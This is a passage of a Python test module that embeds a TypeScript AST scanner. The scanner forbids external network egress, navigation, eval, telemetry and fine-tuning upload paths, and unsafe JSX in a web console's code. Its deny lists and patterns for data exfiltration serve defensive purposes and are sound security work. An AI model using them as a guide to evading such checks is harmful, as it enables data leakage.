        if (ts.isFunctionDeclaration(cur) || ts.isArrowFunction(cur) || ts.isFunctionExpression(cur)) {
          const hasUrlParam = cur.parameters.some(
            (p) => ts.isIdentifier(p.name) && p.name.text === 'url'
          );
          if (hasUrlParam) {
            if (rel === 'web/src/console/session.ts') {
              // Strictly ONLY inside `export function useConsoleRead()` (rejects any new helper like leakOut(url)!)
              let anc = cur.parent;
              while (anc) {
                if (ts.isFunctionDeclaration(anc) && anc.name && anc.name.text === 'useConsoleRead') {
                  return true;
                }
                anc = anc.parent;
              }
              return false;
            }
            if (ts.isFunctionDeclaration(cur) && cur.name && cur.name.text === 'post') return true;
            if (
              rel === 'web/src/console/SeriousEvent.tsx' &&
              ts.isFunctionDeclaration(cur) &&
              cur.name &&
              cur.name.text === 'postSeriousEvent'
            ) {
              return true;
            }
            if (cur.parent && ts.isVariableDeclaration(cur.parent) && ts.isIdentifier(cur.parent.name) && cur.parent.name.text === 'act') return true;
          }
        }
        cur = cur.parent;
      }
      return false;
    }

    function isSafeSameOriginHrefExpr(expr, depth = 0) {
      if (!expr || depth > 6) return false;
      if (ts.isParenthesizedExpression(expr)) return isSafeSameOriginHrefExpr(expr.expression, depth + 1);
      if (ts.isStringLiteral(expr) || ts.isNoSubstitutionTemplateLiteral(expr)) {
        const s = expr.text.trim();
        if (s === 'tel:911' || s === ('tel:' + '555' + '-0199') || s === ('tel:' + '555' + '-0100')) return true;
        if (isExternalOrWhatwgUrl(s) || s.includes('\\')) return false;
        return /^\/(?:[A-Za-z0-9._?=&/-]*)$/.test(s) && !s.startsWith('//');
      }
      if (ts.isTemplateExpression(expr)) {
        const h = expr.head.text;
        return h.startsWith('/') && !h.startsWith('//') && !h.includes('\\') && !isExternalOrWhatwgUrl(h);
      }
      if (ts.isConditionalExpression(expr)) {
        return isSafeSameOriginHrefExpr(expr.whenTrue, depth + 1) && isSafeSameOriginHrefExpr(expr.whenFalse, depth + 1);
      }
      if (ts.isIdentifier(expr)) {
        if (constCounts.get(expr.text) === 1 && constInits.has(expr.text)) {
          return isSafeSameOriginHrefExpr(constInits.get(expr.text), depth + 1);
        }
      }
      if (
        rel === 'web/src/console/Appeals.tsx' &&
        ts.isCallExpression(expr) &&
        ts.isIdentifier(expr.expression) &&
        expr.expression.text === 'cardHref'
      ) {
        const init = constInits.get('cardHref');
        if (init && ts.isArrowFunction(init) && isSafeSameOriginHrefExpr(init.body, depth + 1)) {
          return true;
        }
      }
      return false;
    }

    function auditViteConfigSchema() {
      let sawExport = false;
      for (const st of sf.statements) {
        if (ts.isImportDeclaration(st)) continue;
        if (!ts.isExportAssignment(st)) {
          report(st, 'vite.config may only contain imports and export default defineConfig(...)');
          continue;
        }
        sawExport = true;
        const expr = st.expression;
        if (
          !ts.isCallExpression(expr) ||
          !ts.isIdentifier(expr.expression) ||
          expr.expression.text !== 'defineConfig' ||
          expr.arguments.length !== 1 ||
          !ts.isObjectLiteralExpression(expr.arguments[0])
        ) {
          report(expr, 'vite.config default export must be defineConfig({...})');
          continue;
        }
        for (const prop of expr.arguments[0].properties) {
          if (!ts.isPropertyAssignment(prop) || !ts.isIdentifier(prop.name)) {
            report(prop, 'unallowlisted non-literal property in vite.config');
            continue;
          }
          const pname = prop.name.text;
          if (pname === 'plugins') {
            if (
              !ts.isArrayLiteralExpression(prop.initializer) ||
              prop.initializer.elements.length !== 1 ||
              !ts.isCallExpression(prop.initializer.elements[0]) ||
              !ts.isIdentifier(prop.initializer.elements[0].expression) ||
              prop.initializer.elements[0].expression.text !== 'react' ||
              prop.initializer.elements[0].arguments.length !== 0
            ) {
              report(prop, 'vite.config plugins must be [react()] only');
            }
          } else if (pname === 'server') {
            if (!ts.isObjectLiteralExpression(prop.initializer)) {
              report(prop, 'vite.config server must be an object literal');
              continue;
            }
            for (const sp of prop.initializer.properties) {
              if (!ts.isPropertyAssignment(sp) || !ts.isIdentifier(sp.name) || sp.name.text !== 'proxy') {
                report(sp, 'unallowlisted vite.config server key');
                continue;
              }
              if (!ts.isObjectLiteralExpression(sp.initializer)) {
                report(sp, 'vite.config server.proxy must be an object literal');
                continue;
              }
              for (const pp of sp.initializer.properties) {
                const pk = ts.isPropertyAssignment(pp) && (ts.isStringLiteral(pp.name) || ts.isIdentifier(pp.name))
                  ? pp.name.text : null;
                const pv = ts.isPropertyAssignment(pp) && ts.isStringLiteral(pp.initializer)
                  ? pp.initializer.text : null;
                if (pk !== '/api' || pv !== 'http://127.0.0.1:8000') {
                  report(pp, `unallowlisted vite.config proxy entry ${JSON.stringify(pk)} -> ${JSON.stringify(pv)}`);
                }
              }
            }
          } else {
            report(prop, `unallowlisted top-level vite.config key ${JSON.stringify(pname)}`);
          }
        }
      }
      if (!sawExport) report(sf, 'vite.config missing default export');
    }

    function checkImportSpec(node, spec) {
      if (spec.startsWith('.')) {
        if (isRelativeTestOrFixtureImport(spec, rel)) {
          report(node, `forbidden import of test/spec/fixture/harness module ${JSON.stringify(spec)}`);
        }
        return;
      }
      if (!allowedBare.has(spec)) {
        report(node, `unallowlisted package import ${JSON.stringify(spec)}`);
      }
    }

    function resolveTemplateStr(node) {
      let out = node.head.text;
      for (const span of node.templateSpans) {
        const piece = resolveStaticStr(span.expression);
        out += (piece !== null ? piece : '<DYN>') + span.literal.text;
      }
      return out;
    }

    const CDP_BLOCKLIST_WILDCARDS = new Set([
      'http://*',
      'https://*',
      'ws://*',
      'wss://*',
    ]);
    function isAuditedCdpBlocklistWildcard(strNode) {
      if (rel !== 'web/src/a11y.chromium.mjs') return false;
      if (!ts.isStringLiteral(strNode) || !CDP_BLOCKLIST_WILDCARDS.has(strNode.text)) return false;
      const arr = strNode.parent;
      if (!arr || !ts.isArrayLiteralExpression(arr)) return false;
      const prop = arr.parent;
      if (!prop || !ts.isPropertyAssignment(prop)) return false;
      const pname = (ts.isIdentifier(prop.name) || ts.isStringLiteral(prop.name)) ? prop.name.text : null;
      if (pname !== 'urls') return false;
      const obj = prop.parent;
      if (!obj || !ts.isObjectLiteralExpression(obj)) return false;
      const call = obj.parent;
      if (
        !call ||
        !ts.isCallExpression(call) ||
        !ts.isIdentifier(call.expression) ||
        call.expression.text !== 'session' ||
        call.arguments.length < 2 ||
        call.arguments[1] !== obj
      ) {
        return false;
      }
      const methodArg = call.arguments[0];
      return ts.isStringLiteral(methodArg) && methodArg.text === 'Network.setBlockedURLs';
    }

    function visitHarness(node) {
      if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.PlusToken) {
        const folded = resolveStaticStr(node);
        if (folded !== null && isNonLoopbackExternalUrl(folded)) {
          report(node, `non-loopback external URL literal in test harness ${JSON.stringify(folded)}`);
        }
      }
      if (ts.isStringLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) {
        const p = node.parent;
        const isModSpec = p && (ts.isImportDeclaration(p) || ts.isExportDeclaration(p)) && p.moduleSpecifier === node;
        if (!isModSpec && isNonLoopbackExternalUrl(node.text) && !isAuditedCdpBlocklistWildcard(node)) {
          report(node, `non-loopback external URL literal in test harness ${JSON.stringify(node.text)}`);
        }
      }
      if (ts.isTemplateExpression(node)) {
        const folded = resolveTemplateStr(node);
        if (isNonLoopbackExternalUrl(folded)) {
          report(node, `non-loopback external URL template in test harness ${JSON.stringify(folded)}`);
        }
      }
      ts.forEachChild(node, visitHarness);
    }

    function checkStringValue(node, text) {
      if (isViteConfig && text === 'http://127.0.0.1:8000') {
        return;
      }
      if (isExternalOrWhatwgUrl(text)) {
        report(node, `external or protocol/WHATWG URL literal ${JSON.stringify(text)}`);
      }
      const low = text.toLowerCase();
      if (/\/(?:v1\/)?(?:fine[_-]?tun|uploads|datasets|telemetry|ingest)/.test(low)) {
        report(node, `forbidden training/telemetry path literal ${JSON.stringify(text)}`);
      }
    }

    function visit(node) {
      if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.PlusToken) {
        const folded = resolveStaticStr(node);
        if (folded !== null) {
          checkStringValue(node, folded);
        }
      }
      if (ts.isElementAccessExpression(node) && node.argumentExpression) {
        const key = resolveStaticStr(node.argumentExpression);
        const targetExpr = unwrapTsExpr(node.expression);
        const isGlobalHost =
          (ts.isIdentifier(targetExpr) && GLOBAL_NET_HOSTS.has(targetExpr.text)) ||
          (ts.isPropertyAccessExpression(targetExpr) && GLOBAL_NET_HOSTS.has(targetExpr.name.text));
        if (isGlobalHost) {
          report(node, `forbidden dynamic/computed access on global host [...]`);
        } else if (
          key &&
          (FORBIDDEN_NET_IDS.has(key) ||
            FORBIDDEN_PROP_NAMES.has(key) ||
            key === 'fetch' ||
            key === 'createElement' ||
            key === 'cloneElement' ||
            key === 'createElementNS')
        ) {
          report(node, `forbidden computed browser network/DOM access [${JSON.stringify(key)}]`);
        }
      }
      if (ts.isBindingElement(node)) {
        const bn =
          node.propertyName && (ts.isIdentifier(node.propertyName) || ts.isStringLiteral(node.propertyName))
            ? node.propertyName.text
            : (ts.isIdentifier(node.name) ? node.name.text : null);
        if (
          bn &&
          (bn === 'createElement' ||
            bn === 'cloneElement' ||
            bn === 'createElementNS' ||
            bn === 'useConsoleRead' ||
            bn === 'fetch' ||
            FORBIDDEN_PROP_NAMES.has(bn) ||
            FORBIDDEN_NET_IDS.has(bn))
        ) {
          report(node, `forbidden destructuring of ${bn}`);
        }
      }
      if (ts.isPropertyAccessExpression(node)) {
        const prop = node.name.text;
        if (FORBIDDEN_PROP_NAMES.has(prop)) {
          report(node, `forbidden browser egress/DOM API .${prop}`);
        }
        if (prop === 'createElement') {
          const p = node.parent;
          const isDirectCall = p && ts.isCallExpression(p) && p.expression === node;
          if (!isDirectCall) {
            report(node, 'forbidden non-call reference/aliasing of .createElement');
          }
        }
        if (
          prop === 'fetch' &&
          ts.isIdentifier(node.expression) &&
          GLOBAL_NET_HOSTS.has(node.expression.text)
        ) {
          report(node, `forbidden indirect fetch via ${node.expression.text}.fetch`);
        }
        if (
          prop === 'open' &&
          ts.isIdentifier(node.expression) &&
          (node.expression.text === 'window' || node.expression.text === 'globalThis' || node.expression.text === 'self')
        ) {
          report(node, `forbidden navigation ${node.expression.text}.open`);
        }
        if (
          prop === 'write' &&
          ts.isIdentifier(node.expression) &&
          node.expression.text === 'document'
        ) {
          report(node, 'forbidden document.write');
        }
        if (prop === 'assign' || prop === 'replace') {
          const baseTxt = ts.isIdentifier(node.expression)
            ? node.expression.text
            : (ts.isPropertyAccessExpression(node.expression) ? node.expression.name.text : null);
          if (baseTxt === 'location') {
            report(node, `forbidden location.${prop} navigation`);
          }
        }
      }
      // Forbid assignment to `location.href = ...` / `window.location = ...` / `document.location = ...`
      if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
        if (ts.isPropertyAccessExpression(node.left)) {
          const lp = node.left.name.text;
          const lbase = ts.isIdentifier(node.left.expression)
            ? node.left.expression.text
            : (ts.isPropertyAccessExpression(node.left.expression) ? node.left.expression.name.text : null);
          if ((lbase === 'location' && lp === 'href') || (GLOBAL_NET_HOSTS.has(lbase) && lp === 'location')) {
            report(node, `forbidden navigation assignment ${lbase}.${lp} = ...`);
          }
          if (lbase === 'style' && (FORBIDDEN_CSS_URL_STYLE_KEYS.has(lp) || lp === 'cssText')) {
            report(node, `forbidden DOM style assignment style.${lp} = ...`);
          }
        }
      }
      // Audit JSX elements (JsxOpeningElement / JsxSelfClosingElement)
      if (ts.isJsxOpeningElement(node) || ts.isJsxSelfClosingElement(node)) {
        if (ts.isIdentifier(node.tagName)) {
          const tag = node.tagName.text;
          if (FORBIDDEN_JSX_TAGS.has(tag)) {
            report(node, `forbidden JSX egress/media tag <${tag}>`);
          }
          for (const attr of node.attributes.properties) {
            if (ts.isJsxSpreadAttribute(attr)) {
              report(attr, `forbidden JSX spread attribute on <${tag}>`);
              continue;
            }
            if (!ts.isJsxAttribute(attr) || !ts.isIdentifier(attr.name)) continue;
            const aname = attr.name.text;
            if (aname === 'dangerouslySetInnerHTML') {
              report(attr, 'forbidden JSX dangerouslySetInnerHTML');
            }
            if (aname === 'style' && attr.initializer) {
              if (ts.isStringLiteral(attr.initializer)) {
                if (/url\s*\(/i.test(attr.initializer.text)) {
                  report(attr, 'forbidden url(...) inside JSX style attribute');
                }
              } else if (ts.isJsxExpression(attr.initializer) && attr.initializer.expression) {
                const styleExpr = attr.initializer.expression;
                if (ts.isObjectLiteralExpression(styleExpr)) {
                  for (const prop of styleExpr.properties) {
                    if (ts.isSpreadAssignment(prop)) {
                      report(prop, 'forbidden spread inside JSX style={{ ... }}');
                    } else if (ts.isPropertyAssignment(prop)) {
                      const kname = (ts.isIdentifier(prop.name) || ts.isStringLiteral(prop.name))
                        ? prop.name.text
                        : (ts.isComputedPropertyName(prop.name) ? resolveStaticStr(prop.name.expression) : null);
                      if (kname === null) {
                        report(prop, 'forbidden dynamic/computed key in JSX style={{ ... }}');
                      } else if (FORBIDDEN_CSS_URL_STYLE_KEYS.has(kname)) {
                        const sval = resolveStaticStr(prop.initializer);
                        if (sval === null || /url\s*\(/i.test(sval)) {
                          report(prop, `forbidden JSX style ${kname} with non-literal or url(...) value`);
                        }
                      }
                    } else if (ts.isShorthandPropertyAssignment(prop)) {
                      if (FORBIDDEN_CSS_URL_STYLE_KEYS.has(prop.name.text)) {
                        report(prop, `forbidden dynamic JSX style ${prop.name.text}`);
                      }
                    }
                  }
                } else {
                  report(attr, 'JSX style={...} must be a static object literal');
                }
              }
            }
            if (tag === 'form' && aname === 'action') {
              report(attr, 'forbidden <form action=...> attribute in JSX');
            }
            if (tag === 'a' && aname === 'href') {
              if (!attr.initializer) {
                report(attr, 'empty <a href> in JSX');
              } else if (ts.isStringLiteral(attr.initializer)) {
                if (!isSafeSameOriginHrefExpr(attr.initializer)) {
                  report(attr, `unallowlisted <a href=${JSON.stringify(attr.initializer.text)}>`);
                }
              } else if (ts.isJsxExpression(attr.initializer) && attr.initializer.expression) {
                if (!isSafeSameOriginHrefExpr(attr.initializer.expression)) {
                  report(attr, 'non-static or external <a href={...}> in JSX');
                }
              }
            }
          }
        }
      }
      if (ts.isImportDeclaration(node) || ts.isExportDeclaration(node)) {
        if (node.moduleSpecifier && ts.isStringLiteral(node.moduleSpecifier)) {
          checkImportSpec(node, node.moduleSpecifier.text);
        }
      }
      if (ts.isCallExpression(node)) {
        if (node.expression.kind === ts.SyntaxKind.ImportKeyword) {
          report(node, 'forbidden dynamic import() in shipped web code');
        }
        // Direct call on `useConsoleRead()(url)` without naming
        if (isUseConsoleReadCall(node.expression)) {
          if (node.arguments.length === 0 || !isApiPathExpr(node.arguments[0])) {
            report(node, 'useConsoleRead()(...) target must be a static /api/ path expression');
          }
        }
        if (ts.isIdentifier(node.expression)) {
          const fn = node.expression.text;
          if (fn === 'require' || fn === 'eval' || fn === 'Function' || fn === 'open') {
            report(node, `forbidden dynamic/navigation call ${fn}()`);
          }
          if (cloneElementAliases.has(fn)) {
            if (node.arguments.length >= 2) {
              const propsArg = unwrapTsExpr(node.arguments[1]);
              if (!ts.isObjectLiteralExpression(propsArg)) {
                report(node, `forbidden dynamic props in ${fn}()`);
              } else {
                for (const pr of propsArg.properties) {
                  if (ts.isSpreadAssignment(pr)) {
                    report(pr, `forbidden spread prop in ${fn}()`);
                  } else if (ts.isPropertyAssignment(pr) || ts.isShorthandPropertyAssignment(pr)) {
                    const kn = (ts.isIdentifier(pr.name) || ts.isStringLiteral(pr.name)) ? pr.name.text : null;
                    if (kn === null || FORBIDDEN_CLONE_PROPS.has(kn)) {
                      report(pr, `forbidden ${fn}() prop ${JSON.stringify(kn)}`);
                    }
                  }
                }
              }
            }
          }
          if (createElementAliases.has(fn)) {
            if (node.arguments.length === 0) {
              report(node, 'createElement() with no tag');
            } else {
              const arg0 = unwrapTsExpr(node.arguments[0]);
              const tag = resolveStaticStr(arg0);
              if (tag !== null) {
                if (FORBIDDEN_CREATE_ELEMENT_TAGS.has(tag.toLowerCase())) {
                  report(node, `forbidden createElement(${JSON.stringify(tag)})`);
                }
              } else {
                // Allow React Context.Provider / PascalCase component identifiers only
                const isProviderProp =
                  ts.isPropertyAccessExpression(arg0) &&
                  ts.isIdentifier(arg0.expression) &&
                  /^[A-Z]/.test(arg0.expression.text) &&
                  arg0.name.text === 'Provider';
                const isPascalComp =
                  ts.isIdentifier(arg0) &&
                  /^[A-Z]/.test(arg0.text) &&
                  !(constCounts.get(arg0.text) === 1 && constInits.has(arg0.text) && resolveStaticStr(constInits.get(arg0.text)) !== null);
                if (!isProviderProp && !isPascalComp) {
                  report(node, 'forbidden dynamic createElement() tag');
                }
              }
            }
          }
          if (fn === 'fetch') {
            if (node.arguments.length === 0) {
              report(node, 'fetch() called without /api/ URL');
            } else {
              const arg0 = node.arguments[0];
              if (!isApiPathExpr(arg0) && !isAuditedConsoleFetchParam(node, arg0)) {
                report(node, 'fetch() target must be a static /api/ path expression');
              }
            }
          }
          if (consoleReadAliases.has(fn) && node.arguments.length > 0) {
            if (!isApiPathExpr(node.arguments[0])) {
              report(node, `${fn}() target must be a static /api/ path expression`);
            }
          }
          if (
            AUDITED_FETCH_PARAM_FILES.has(rel) &&
            (fn === 'post' || fn === 'act' || (rel === 'web/src/console/SeriousEvent.tsx' && fn === 'postSeriousEvent')) &&
            node.arguments.length > 0
          ) {
            const arg0 = node.arguments[0];
            const isHoldsProp = rel === 'web/src/console/Holds.tsx' && ts.isIdentifier(arg0) && arg0.text === 'url';
            const isSeriousEventRouteProp = rel === 'web/src/console/SeriousEvent.tsx' && ts.isIdentifier(arg0) && arg0.text === 'route';
            if (!isApiPathExpr(arg0) && !isHoldsProp && !isSeriousEventRouteProp) {
              let okLocal = false;
              if (ts.isIdentifier(arg0)) {
                let p = node.parent;
                while (p && !ts.isBlock(p)) p = p.parent;
                while (p && !okLocal) {
                  if (ts.isBlock(p)) {
                    for (const st of p.statements) {
                      if (ts.isVariableStatement(st) && (st.declarationList.flags & ts.NodeFlags.Const) !== 0) {
                        for (const d of st.declarationList.declarations) {
                          if (ts.isIdentifier(d.name) && d.name.text === arg0.text && isApiPathExpr(d.initializer)) {
                            okLocal = true;
                          }
                        }
                      }
                    }
                  }
                  p = p.parent;
                }
              }
              if (!okLocal) {
                report(node, `${fn}() URL argument must resolve to a static /api/ path`);
              }
            }
          }
        }
        if (ts.isPropertyAccessExpression(node.expression)) {
          const prop = node.expression.name.text;
          if (
            prop === 'createElement' &&
            ts.isIdentifier(node.expression.expression) &&
            (node.expression.expression.text === 'document' || reactNamespaceAliases.has(node.expression.expression.text))
          ) {
            if (node.arguments.length === 0) {
              report(node, `${node.expression.expression.text}.createElement() with no tag`);
            } else {
              const arg0 = unwrapTsExpr(node.arguments[0]);
              const tag = resolveStaticStr(arg0);
              if (node.expression.expression.text === 'document') {
                if (tag === null || FORBIDDEN_CREATE_ELEMENT_TAGS.has(tag.toLowerCase())) {
                  report(node, `forbidden document.createElement(${JSON.stringify(tag)})`);
                }
              } else {
                if (tag !== null) {
                  if (FORBIDDEN_CREATE_ELEMENT_TAGS.has(tag.toLowerCase())) {
                    report(node, `forbidden React.createElement(${JSON.stringify(tag)})`);
                  }
                } else {
                  const isProviderProp =
                    ts.isPropertyAccessExpression(arg0) &&
                    ts.isIdentifier(arg0.expression) &&
                    /^[A-Z]/.test(arg0.expression.text) &&
                    arg0.name.text === 'Provider';
                  const isPascalComp = ts.isIdentifier(arg0) && /^[A-Z]/.test(arg0.text);
                  if (!isProviderProp && !isPascalComp) {
                    report(node, 'forbidden dynamic React.createElement() tag');
                  }
                }
              }
            }
          }
        }
      }
      if (
        rel === 'web/src/console/Holds.tsx' &&
        ts.isJsxAttribute(node) &&
        ts.isIdentifier(node.name) &&
        node.name.text === 'url' &&
        node.initializer &&
        ts.isJsxExpression(node.initializer) &&
        node.initializer.expression
      ) {
        if (!isApiPathExpr(node.initializer.expression)) {
          report(node, 'JSX url={...} prop in Holds.tsx must resolve to /api/ path');
        }
      }
      if (
        rel === 'web/src/console/SeriousEvent.tsx' &&
        ts.isJsxAttribute(node) &&
        ts.isIdentifier(node.name) &&
        node.name.text === 'route'
      ) {
        const expr =
          node.initializer && ts.isJsxExpression(node.initializer)
            ? node.initializer.expression
            : node.initializer;
        if (!expr || !isApiPathExpr(expr)) {
          report(node, 'JSX route={...} prop in SeriousEvent.tsx must resolve to /api/ path');
        }
      }
      if (ts.isNewExpression(node)) {
        if (ts.isIdentifier(node.expression)) {
          const cls = node.expression.text;
          if (FORBIDDEN_NET_IDS.has(cls) || cls === 'Function') {
            report(node, `forbidden constructor new ${cls}()`);
          }
        }
      }
      if (ts.isIdentifier(node)) {
        if (FORBIDDEN_NET_IDS.has(node.text)) {
          if (!(node.parent && ts.isNewExpression(node.parent) && node.parent.expression === node)) {
            const p = node.parent;
            const isPropName = p && (ts.isPropertyAssignment(p) || ts.isPropertyAccessExpression(p)) && p.name === node;
            if (!isPropName) {
              report(node, `forbidden browser network symbol ${node.text}`);
            }
          }
        }
        if (node.text === 'fetch') {
          const p = node.parent;
          const isDirectCall = p && ts.isCallExpression(p) && p.expression === node;
          const isPropName = p && (ts.isPropertyAssignment(p) || ts.isPropertyAccessExpression(p) || ts.isPropertySignature(p)) && p.name === node;
          if (!isDirectCall && !isPropName) {
            report(node, 'forbidden non-call reference/aliasing of fetch');
          }
        }
        if (node.text === 'eval' || node.text === 'Function') {
          const p = node.parent;
          const isPropName = p && (ts.isPropertyAssignment(p) || ts.isPropertyAccessExpression(p) || ts.isPropertySignature(p) || ts.isTypeReferenceNode(p)) && (p.name === node || p.typeName === node);
          if (!isPropName) {
            report(node, `forbidden reference/aliasing of ${node.text}`);
          }
        }
        if (node.text === 'open') {
          const p = node.parent;
          const isDirectCall = p && ts.isCallExpression(p) && p.expression === node;
          const isPropName = p && (ts.isPropertyAssignment(p) || ts.isPropertyAccessExpression(p) || ts.isPropertySignature(p) || ts.isJsxAttribute(p)) && p.name === node;
          if (!isDirectCall && !isPropName) {
            report(node, 'forbidden non-call reference/aliasing of open');
          }
        }
        if (
          createElementAliases.has(node.text) ||
          cloneElementAliases.has(node.text) ||
          useConsoleReadHooks.has(node.text)
        ) {
          const p = node.parent;
          const isDirectCall = p && ts.isCallExpression(p) && p.expression === node;
          const isImportOrExport = p && (ts.isImportSpecifier(p) || ts.isExportSpecifier(p));
          const isFnDeclName = p && ts.isFunctionDeclaration(p) && p.name === node;
          const isPropName = p && (ts.isPropertyAssignment(p) || ts.isPropertyAccessExpression(p) || ts.isPropertySignature(p)) && p.name === node;
          if (!isDirectCall && !isImportOrExport && !isFnDeclName && !isPropName) {
            report(node, `forbidden non-call reference/aliasing of ${node.text}`);
          }
        }
        // Forbid aliasing or destructuring global hosts (`window`, `globalThis`, `self`, `navigator`, `document`, `location`, `top`, `parent`, `frames`, `opener`)
        if (GLOBAL_NET_HOSTS.has(node.text)) {
          const p = node.parent;
          const isPropAccessBase = p && ts.isPropertyAccessExpression(p) && p.expression === node;
          const isPropName = p && (
            ts.isPropertyAssignment(p) ||
            ts.isPropertyAccessExpression(p) ||
            ts.isPropertySignature(p) ||
            ts.isJsxAttribute(p) ||
            ts.isBindingElement(p) ||
            ts.isTypeReferenceNode(p) ||
            ts.isParameter(p) ||
            ts.isVariableDeclaration(p) && p.name === node
          ) && (p.name === node || p.typeName === node);
          // Exact single audited local `const parent = last.trail[kept].el` in ReportPage.tsx
          const isAuditedLocalParent =
            rel === 'web/src/ReportPage.tsx' &&
            node.text === 'parent' &&
            constCounts.get('parent') === 1;
          // Exact single audited fallback in ReportPage.tsx: `const doc = target?.ownerDocument ?? document`
          const isAuditedOwnerDocFallback =
            rel === 'web/src/ReportPage.tsx' &&
            node.text === 'document' &&
            p &&
            ts.isBinaryExpression(p) &&
            p.operatorToken.kind === ts.SyntaxKind.QuestionQuestionToken &&
            p.right === node &&
            ts.isPropertyAccessExpression(p.left) &&
            p.left.name.text === 'ownerDocument';
          if (FORBIDDEN_WINDOW_PROXY_HOSTS.has(node.text)) {
            if (!isPropName && !isAuditedLocalParent) {
              report(node, `forbidden window-proxy global reference ${node.text}`);
            }
          } else if (!isPropAccessBase && !isPropName && !isAuditedOwnerDocFallback) {
            report(node, `forbidden aliasing/destructuring/non-member reference to global ${node.text}`);
          }
        }
      }
      // Forbid destructuring or aliasing `window.location` / `window.navigator` / etc.
      if (
        ts.isPropertyAccessExpression(node) &&
        GLOBAL_NET_HOSTS.has(node.name.text)
      ) {
        const p = node.parent;
        const isPropChain = p && ts.isPropertyAccessExpression(p) && p.expression === node;
        if (!isPropChain) {
          report(node, `forbidden aliasing/destructuring/computed access of .${node.name.text}`);
        }
      }
      if (ts.isPropertyAssignment(node)) {
        let keyText = null;
        if (ts.isIdentifier(node.name) || ts.isStringLiteral(node.name)) {
          keyText = node.name.text.toLowerCase();
        }
        if (keyText && FORBIDDEN_KEYS.has(keyText)) {
          report(node, `forbidden training/sharing property ${JSON.stringify(keyText)}`);
        }
      }
      if (ts.isStringLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) {
        const p = node.parent;
        const isModSpec = p && (ts.isImportDeclaration(p) || ts.isExportDeclaration(p)) && p.moduleSpecifier === node;
        if (!isModSpec) {
          checkStringValue(node, node.text);
        }
      }
      if (ts.isTemplateExpression(node)) {
        checkStringValue(node, node.head.text);
        for (const span of node.templateSpans) {
          checkStringValue(span, span.literal.text);
        }
      }
      ts.forEachChild(node, visit);
    }

    if (item.mode === 'harness') {
      visitHarness(sf);
      continue;
    }
    if (isViteConfig) {
      auditViteConfigSchema();
    }
    visit(sf);
  }
  return findings;
}

const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
rl.on('line', (line) => {
  if (!line) return;
  const req = JSON.parse(line);
  const res = scanBatch(req.files || []);
  process.stdout.write(JSON.stringify(res) + '\n');
});
"""

_TS_WORKER_PROC: subprocess.Popen | None = None
_TS_WORKER_ROOT: pathlib.Path | None = None


def _close_ts_worker() -> None:
    global _TS_WORKER_PROC, _TS_WORKER_ROOT
    proc = _TS_WORKER_PROC
    _TS_WORKER_PROC = None
    _TS_WORKER_ROOT = None
    if proc is None:
        return
    try:
        if proc.stdin:
            proc.stdin.close()
        if proc.stdout:
            proc.stdout.close()
        if proc.stderr:
            proc.stderr.close()
        proc.wait(timeout=5)
    except Exception:
        proc.kill()
        proc.wait(timeout=2)


def tearDownModule() -> None:  # noqa: N802 — unittest module teardown hook
    _close_ts_worker()


def _typescript_module_path(root: pathlib.Path = REPO_ROOT) -> pathlib.Path:
    ts_path = root / "web" / "node_modules" / "typescript"
    if not ts_path.exists():
        raise AssertionError(
            f"web/node_modules/typescript is required (zero skipped TS tests): missing at {ts_path}"
        )
    return ts_path


def scan_web_js_ts_batch(
    files: list[tuple[str, str]],
    *,
    root: pathlib.Path = REPO_ROOT,
    mode: str = "shipped",
) -> list[str]:
    """Scan a batch of (rel_posix_path, source_text) TS/JS files via a persistent TS compiler worker."""
    global _TS_WORKER_PROC, _TS_WORKER_ROOT
    if not files:
        return []
    ts_path = _typescript_module_path(root)
    if (
        _TS_WORKER_PROC is None
        or _TS_WORKER_PROC.poll() is not None
        or _TS_WORKER_ROOT != root
    ):
        _close_ts_worker()
        _TS_WORKER_PROC = subprocess.Popen(
            ["node", "-e", _TS_AST_SCANNER_JS, str(ts_path)],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        _TS_WORKER_ROOT = root
    assert _TS_WORKER_PROC.stdin is not None and _TS_WORKER_PROC.stdout is not None
    _TS_WORKER_PROC.stdin.write(
        json.dumps({"files": [{"rel": r, "content": c, "mode": mode} for r, c in files]}) + "\n"
    )
    _TS_WORKER_PROC.stdin.flush()
    line = _TS_WORKER_PROC.stdout.readline()
    if not line:
        err = _TS_WORKER_PROC.stderr.read() if _TS_WORKER_PROC.stderr else ""
        _close_ts_worker()
        raise RuntimeError(f"TypeScript AST worker exited unexpectedly: {err.strip()}")
    return json.loads(line)


def scan_web_tree(root: pathlib.Path = REPO_ROOT) -> list[str]:
    findings: list[str] = []
    js_ts_batch: list[tuple[str, str]] = []
    for path in iter_shipped_web_files(root):
        rel_posix = path.relative_to(root).as_posix()
        suffix = path.suffix.lower()
        if rel_posix.startswith("web/vendor/") or rel_posix.startswith("web/public/"):
            # Any file dropped into web/vendor/ or web/public/ is scanned AND
            # unexpected executable/script assets fail closed.
            if suffix not in _WEB_CODE_SUFFIXES and suffix not in (".css", ".html", ".htm", ".json"):
                findings.append(
                    f"{rel_posix}: unallowlisted asset under web/public or web/vendor"
                )
                continue
        if suffix in _WEB_CODE_SUFFIXES:
            js_ts_batch.append((rel_posix, path.read_text(encoding="utf-8")))
        elif suffix == ".css":
            findings.extend(scan_web_css(path.read_text(encoding="utf-8"), source=rel_posix))
        elif suffix in (".html", ".htm"):
            findings.extend(
                scan_index_html(
                    path.read_text(encoding="utf-8"),
                    source=rel_posix,
                    strict_index=(rel_posix == "web/index.html"),
                )
            )
        elif suffix == ".json":
            # Ensure JSON data assets carry no external URLs.
            raw = path.read_text(encoding="utf-8")
            try:
                parsed = json.loads(raw)
            except Exception as exc:
                findings.append(f"{rel_posix}: invalid JSON ({type(exc).__name__})")
                continue
            stack = [parsed]
            while stack:
                item = stack.pop()
                if isinstance(item, str):
                    if _is_external_or_whatwg_host_url(item):
                        findings.append(f"{rel_posix}: external URL in JSON data {item!r}")
                elif isinstance(item, dict):
                    stack.extend(item.keys())
                    stack.extend(item.values())
                elif isinstance(item, list):
                    stack.extend(item)
        else:
            findings.append(f"{rel_posix}: unallowlisted shipped web file type {suffix!r}")

    findings.extend(scan_web_js_ts_batch(js_ts_batch, root=root, mode="shipped"))
